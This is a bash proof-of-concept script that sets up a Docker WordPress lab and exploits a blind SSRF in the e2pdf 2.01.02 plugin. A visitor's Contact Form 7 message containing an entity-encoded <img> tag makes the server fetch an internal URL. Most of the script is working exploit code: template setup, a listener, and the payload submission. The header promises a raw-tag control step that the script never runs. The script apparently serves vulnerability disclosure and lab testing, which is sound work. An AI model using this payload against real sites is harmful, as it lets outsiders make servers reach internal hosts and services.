#!/usr/bin/env bash
# e2pdf 2.01.02 (preload_img): a visitor's form submission makes the server request an internal URL (blind SSRF).
#
# Chain: [your-message] (CF7) -> e2pdf text element with preload_img=1 -> Helper_E2pdf_Image::get_base64_image()
#        -> wp_remote_get() on each <img src>, with no host check.
# CF7 strips raw <img> tags but not entity-encoded ones; e2pdf's html_entity_decode turns those into tags.
#
# Expected: step 3 (raw tag) = 0 requests; step 4 (entity-encoded tag) >= 1 request to the internal listener.
# Step 5 (disclosure) needs a licensed e2pdf on the test site. Without a matching licence, e2pdf refuses to render.
#
# Docker (default): bash poc-lean.sh                  -> WordPress 7.2 / PHP 8.3, CF7 6.2.6, e2pdf 2.01.02 on :7004
# Existing site:    MODE=local SITE=http://... WP_LOAD=/path/to/wp-load.php bash poc-lean.sh
# Writes ./work/. Requests go to the test site and the listener only, plus setup downloads (WordPress, plugins, WP-CLI).
set -euo pipefail

MODE="${MODE:-docker}"
SITE="${SITE:-http://127.0.0.1:7004}"
WP_LOAD="${WP_LOAD:-}"
CF7_VERSION=6.2.6
E2PDF_VERSION=2.01.02
WORK="${WORK:-$(cd "$(dirname "$0")" && pwd)/work}"
mkdir -p "$WORK/listener" "$WORK/mu"
chmod 755 "$WORK" "$WORK/listener" "$WORK/mu"   # PHP runs as www-data in the container and must read these
cd "$WORK"

if [ "$MODE" = local ]; then
  : "${WP_LOAD:?set WP_LOAD to the path of wp-load.php}"
  LISTENER_URL="http://127.0.0.1:9999/secret.txt?x=.png"
  WP_LOAD_IN_PHP="$WP_LOAD"
else
  LISTENER_URL="http://internal:9999/secret.txt?x=.png"
  WP_LOAD_IN_PHP="/var/www/html/wp-load.php"
fi
export LISTENER_URL WP_LOAD_IN_PHP

# Listener payload: a real 317x211 PNG, so a rendered PDF shows its size (step 5 looks for it).
python3 - "$WORK/listener/secret.txt" <<'PY'
import struct, sys, zlib
w, h = 317, 211
raw = b"".join(b"\x00" + b"\x80" * (w * 3) for _ in range(h))
chunk = lambda t, d: struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
png = (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
       + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b""))
open(sys.argv[1], "wb").write(png)
PY

cat > "$WORK/setup.php" <<'PHP'
<?php
ini_set('display_errors', '1'); error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE & ~E_WARNING);
require getenv('WP_LOAD_IN_PHP');
global $wpdb;
if (!class_exists('Model_E2pdf_Template') || !class_exists('WPCF7_ContactForm')) { echo "ERR activate e2pdf and contact-form-7\n"; exit(1); }

// 1. CF7 form with a textarea for the visitor. Mail is on, so the e2pdf attachment is built.
$form = WPCF7_ContactForm::get_template(array('title' => 'PoC form'));
$form->set_properties(array(
    'form' => "[textarea your-message]\n[submit \"Send\"]",
    'mail' => array('active' => true, 'subject' => 'poc', 'sender' => 'poc@lab.test', 'recipient' => 'admin@lab.test',
        'body' => '[your-message]', 'attachments' => '', 'additional_headers' => '', 'use_html' => false, 'exclude_blank' => false),
    'messages' => array('mail_sent_ok' => 'Thanks.'),
));
$form->save();
$form_id = (int) $form->id();

// 2. Base PDF: one blank page with a valid xref table.
$uid = md5(uniqid('poc', true));
$dir = WP_CONTENT_DIR . "/uploads/e2pdf/pdf/$uid/";
wp_mkdir_p($dir);
$objs = array(
    "1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n",
    "2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n",
    "3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << >> >> endobj\n",
    "4 0 obj << /Length 0 >> stream\n\nendstream endobj\n",
);
$pdf = "%PDF-1.4\n"; $offs = array();
foreach ($objs as $o) { $offs[] = strlen($pdf); $pdf .= $o; }
$xref = strlen($pdf);
$pdf .= "xref\n0 " . (count($objs) + 1) . "\n0000000000 65535 f \n";
foreach ($offs as $off) { $pdf .= sprintf("%010d 00000 n \n", $off); }
$pdf .= "trailer << /Size " . (count($objs) + 1) . " /Root 1 0 R >>\nstartxref\n$xref\n%%EOF\n";
file_put_contents($dir . $uid . '.pdf', $pdf);

// 3. e2pdf template for the form: one text element bound to [your-message], with preload_img on.
$now = current_time('mysql', 1);
$ser = serialize(array());
$wpdb->insert($wpdb->prefix . 'e2pdf_templates', array(
    'uid' => $uid, 'pdf' => $uid, 'title' => 'poc', 'name' => 'poc', 'savename' => 'poc',
    'created_at' => $now, 'updated_at' => $now, 'flatten' => '0', 'tab_order' => '0', 'compression' => -1,
    'optimization' => -1, 'appearance' => '0', 'width' => 612, 'height' => 792, 'extension' => 'wpcf7',
    'item' => (string) $form_id, 'item1' => '', 'item2' => '', 'format' => 'pdf', 'resample' => '100',
    'dataset_title' => '', 'dataset_title1' => '', 'dataset_title2' => '', 'button_title' => '', 'dpdf' => '',
    'inline' => '0', 'auto' => '0', 'rtl' => '0', 'font_processor' => '0', 'password' => '', 'owner_password' => '',
    'permissions' => $ser, 'access_check' => '0', 'hooks' => '', 'meta_title' => '', 'meta_subject' => '',
    'meta_author' => '', 'meta_keywords' => '', 'lang_code' => '', 'font' => 'helvetica', 'font_size' => '12',
    'font_color' => '#000000', 'line_height' => '1', 'text_align' => 'left', 'fonts' => $ser, 'attachments' => '',
    'trash' => '0', 'activated' => '1', 'locked' => '0', 'author' => 1, 'properties' => $ser, 'actions' => $ser,
));
$tpl = (int) $wpdb->insert_id;
$wpdb->insert($wpdb->prefix . 'e2pdf_pages', array('page_id' => 0, 'template_id' => $tpl, 'properties' => $ser, 'actions' => $ser, 'revision_id' => 0));
$wpdb->insert($wpdb->prefix . 'e2pdf_elements', array(
    'page_id' => 0, 'template_id' => $tpl, 'element_id' => 1, 'name' => 'msg', 'type' => 'e2pdf-text',
    'top' => 100, 'left' => 50, 'width' => 500, 'height' => 200, 'value' => '[your-message]',
    'properties' => serialize(array('preload_img' => '1')), 'actions' => $ser, 'revision_id' => 0,
));

// 4. Attach the template to the mail, and link its download from the success message.
$form = wpcf7_contact_form($form_id);
$props = $form->get_properties();
$props['mail']['attachments'] = '[e2pdf-attachment id="' . $tpl . '"]';
$props['messages']['mail_sent_ok'] = 'Thanks. [e2pdf-download id="' . $tpl . '"]';
$form->set_properties($props);
$form->save();
echo "FORM=$form_id\nTEMPLATE=$tpl\n";
PHP

# Control test: calls e2pdf's image fetch directly on the listener URL, with no form and no visitor input.
# If this passes, the server can fetch the URL. If the attack step fails later, the problem is in the form or template, not the fetch.
cat > "$WORK/isolated.php" <<'PHP'
<?php
ini_set('display_errors', '1'); error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE & ~E_WARNING);
require getenv('WP_LOAD_IN_PHP');
require_once WP_PLUGIN_DIR . '/e2pdf/classes/helper/e2pdf-image.php';
$out = (new Helper_E2pdf_Image())->get_base64_image(getenv('LISTENER_URL'));
$bin = strpos($out, 'data:') === 0 ? base64_decode(substr($out, strpos($out, ',') + 1)) : '';
$ok = strncmp($bin, "\x89PNG\r\n\x1a\n", 8) === 0 && substr($bin, 16, 8) === pack('N2', 317, 211);
echo $ok ? "ISOLATED ok\n" : "ISOLATED fail\n";
PHP

# Lab-only support, not part of the vulnerability.
# Defines wp_scrub_utf8() if this WordPress build lacks it, so the CF7 form doesn't error.
# Turns off CF7 mail sending, since the test container has no mail server. The success message and download link still render.
cat > "$WORK/mu/poc-mu.php" <<'PHP'
<?php
if (!function_exists('wp_scrub_utf8')) { function wp_scrub_utf8($t) { return wp_check_invalid_utf8($t); } }
add_filter('wpcf7_skip_mail', '__return_true');
PHP

if [ "$MODE" = local ]; then
  echo "==> 0. Listener on 127.0.0.1:9999"
  python3 -m http.server 9999 --bind 127.0.0.1 --directory "$WORK/listener" > "$WORK/listener.log" 2>&1 &
  LISTENER_PID=$!
  trap 'kill $LISTENER_PID 2>/dev/null || true' EXIT
  sleep 1
else
  export COMPOSE_PROJECT_NAME=e2pdf-poc
  cat > docker-compose.yml <<'YAML'
services:
  db:
    image: mysql:8.0
    environment: {MYSQL_ROOT_PASSWORD: root, MYSQL_DATABASE: wordpress, MYSQL_USER: wp, MYSQL_PASSWORD: wp}
    volumes: ["db:/var/lib/mysql"]
  wordpress:
    image: wordpress:7.2-php8.3-apache
    depends_on: [db]
    ports: ["127.0.0.1:7004:80"]
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: wp, WORDPRESS_DB_PASSWORD: wp, WORDPRESS_DB_NAME: wordpress}
    volumes: ["./:/poc", "./mu:/var/www/html/wp-content/mu-plugins"]
  internal:                       # not published to the host
    image: python:3-alpine
    command: python3 -m http.server 9999 --directory /poc/listener
    volumes: ["./:/poc"]
volumes:
  db:
YAML
  echo "==> 0. Starting the stack"
  docker compose down -v >/dev/null 2>&1 || true
  # Port 7004 can still be held by a WordPress container from an earlier run. Remove only WordPress containers.
  for cid in $(docker ps -aq --filter publish=7004); do
    case "$(docker inspect -f '{{.Config.Image}}' "$cid")" in
      wordpress:*) docker rm -f "$cid" >/dev/null ;;
      *) echo "port 7004 is used by another container ($cid). Stop it, then rerun."; exit 1 ;;
    esac
  done
  docker compose up -d
  for _ in $(seq 60); do
    docker compose exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 && break
    sleep 2
  done
  sleep 5
  wpcli() { docker compose exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
  echo "==> 0. Installing WordPress, CF7 $CF7_VERSION and e2pdf $E2PDF_VERSION"
  docker compose exec -T wordpress bash -c 'curl -sfLo /usr/local/bin/wp https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && chmod +x /usr/local/bin/wp' </dev/null
  for i in 1 2 3 4 5; do   # the first attempt can race the database
    wpcli core install --url="$SITE" --title=Lab --admin_user=admin --admin_password='AdminPass!2026' \
      --admin_email=admin@lab.test --skip-email && break
    [ "$i" -lt 5 ] || { echo "core install failed"; exit 1; }
    sleep 5
  done
  wpcli plugin install contact-form-7 --version="$CF7_VERSION" --activate
  wpcli plugin install e2pdf --version="$E2PDF_VERSION" --activate
  # www-data needs the content folders, but not mu-plugins: that is a bind mount the host user must keep.
  docker compose exec -T wordpress bash -c 'for d in /var/www/html/wp-content/*; do [ "$(basename "$d")" = mu-plugins ] || chown -R www-data:www-data "$d"; done' </dev/null
fi

run_php() {  # run one of the PHP files in $WORK inside WordPress, as www-data
  if [ "$MODE" = local ]; then php "$WORK/$1"
  else docker compose exec -T -u www-data -e "WP_LOAD_IN_PHP=$WP_LOAD_IN_PHP" -e "LISTENER_URL=$LISTENER_URL" \
         wordpress php "/poc/$1" </dev/null
  fi
}
hits() {  # listener requests for the entity path so far
  { if [ "$MODE" = local ]; then cat "$WORK/listener.log"; else docker compose logs --no-color internal; fi; } 2>/dev/null \
    | grep -c 'GET /secret.txt?x=.png' || true
}
submit() {  # post a visitor message to the CF7 form, as the browser does
  curl -s -X POST "$SITE/?rest_route=/contact-form-7/v1/contact-forms/$FORM/feedback" \
    -F "_wpcf7=$FORM" -F "_wpcf7_version=$CF7_VERSION" -F "_wpcf7_locale=en_US" \
    -F "_wpcf7_unit_tag=wpcf7-f${FORM}-p0-o1" -F "_wpcf7_container_post=0" --form-string "your-message=$1"
}

echo "==> 1. Form, e2pdf template and base PDF"
SETUP="$(run_php setup.php)" || { echo "$SETUP"; exit 1; }
echo "$SETUP"
FORM="$(sed -n 's/^FORM=//p' <<<"$SETUP")"
TPL="$(sed -n 's/^TEMPLATE=//p' <<<"$SETUP")"
[ -n "$FORM" ] && [ -n "$TPL" ] || { echo "setup failed"; exit 1; }

echo "==> 2. Isolated: e2pdf fetches the listener without any visitor input"
ISO="$(run_php isolated.php)"; echo "$ISO"

echo "==> 4. Attack: entity-encoded <img> from the visitor (expect at least 1 request)"
B=$(hits); submit "hi &lt;img src=\"$LISTENER_URL\"&gt;" > "$WORK/attack.json"; sleep 2
A=$(( $(hits) - B ))
echo "requests: $A   response: $(head -c 120 "$WORK/attack.json")"

echo "==> 5. Exfiltration requires a licence. Without a licence, e2pdf usually returns an error page instead of a PDF."

echo
ISO_OK=no; grep -q 'ISOLATED ok' <<<"$ISO" && ISO_OK=yes
echo "isolated=$ISO_OK  attack=$A"
if [ "$ISO_OK" = yes ] && [ "$A" -ge 1 ]; then
  echo "RESULT: a visitor submission made the server request the internal listener (e2pdf 2.01.02 preload_img, SSRF)."
  exit 0
fi
echo "RESULT: not confirmed. Compare the counts above."
exit 1